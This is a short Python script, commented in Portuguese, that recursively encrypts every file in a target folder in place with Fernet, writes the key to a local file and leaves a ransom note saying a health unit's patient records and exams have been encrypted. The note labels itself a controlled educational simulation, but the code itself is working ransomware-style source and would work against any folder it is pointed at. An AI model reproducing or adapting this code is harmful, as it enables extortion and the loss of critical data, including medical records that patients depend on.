import os
from cryptography.fernet import Fernet

chave = Fernet.generate_key()
with open("chave.key", "wb") as arquivo_chave:
    arquivo_chave.write(chave)

pasta_alvo = "arquivos_teste"
arquivos = []

for raiz, _, nomes_arquivos in os.walk(pasta_alvo):
    for nome in nomes_arquivos:
        arquivos.append(os.path.join(raiz, nome))

fernet = Fernet(chave)
for caminho in arquivos:
    with open(caminho, "rb") as arquivo:
        conteudo = arquivo.read()
    conteudo_criptografado = fernet.encrypt(conteudo)
    with open(caminho, "wb") as arquivo:
        arquivo.write(conteudo_criptografado)

with open("LEIA_ME_RESGATE.txt", "w", encoding="utf-8") as aviso:
    aviso.write("ALERTA DE SEGURANÇA: Os prontuários e exames desta unidade foram criptografados.\n")
    aviso.write("Para restaurar o acesso aos dados dos pacientes, é necessária a chave de descriptografia.\n")
    aviso.write("[AVISO: Simulação educacional controlada - Dados 100% fictícios]\n")

print("Criptografia concluída com sucesso!")